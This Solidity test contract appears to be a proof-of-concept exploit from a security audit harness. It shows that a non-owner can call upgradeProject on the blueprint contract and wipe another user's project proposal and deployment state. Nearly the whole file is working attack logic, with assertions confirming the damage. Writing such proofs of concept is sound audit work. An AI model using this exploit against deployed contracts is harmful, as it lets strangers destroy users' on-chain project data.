// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L04_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        _victim(victim);

        // Victim creates a project and files a proposal request on it.
        vm.prank(victim);
        bytes32 pid = blueprint.createProjectID();
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(
            pid, "dmVyeSBnb29kIHByb3Bvc2Fs", "https://app.crestal.network"
        );

        (, bytes32 propIdBefore, bytes32[] memory depsBefore) = blueprint.getProjectInfo(pid);
        assertTrue(propIdBefore != 0, "setup failed");
        assertTrue(depsBefore.length == 0, "unexpected deps");

        // Victim then files a deployment request on the same project.
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(
            pid, "cHJvcG9zYWw=", "https://app.crestal.network"
        );
        (, bytes32 propId2, bytes32[] memory deps2) = blueprint.getProjectInfo(pid);
        assertTrue(propId2 != 0 && deps2.length == 1, "deployment setup failed");

        // Attacker (anyone, not the project owner) wipes the victim's project state
        // via upgradeProject, which only checks project existence.
        address attacker = address(0xE77);
        _attacker(attacker);

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("nonOwnerUpgradeProjectWipesVictimProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Assert the harmful effect: victim's proposal/deployment state was zeroed
        // by a stranger.
        (, bytes32 propIdAfter, bytes32[] memory depsAfter) = blueprint.getProjectInfo(pid);
        assertEq(propIdAfter, bytes32(0), "victim proposal state not wiped");
        assertEq(depsAfter.length, 0, "victim deployment list not wiped");
    }
}
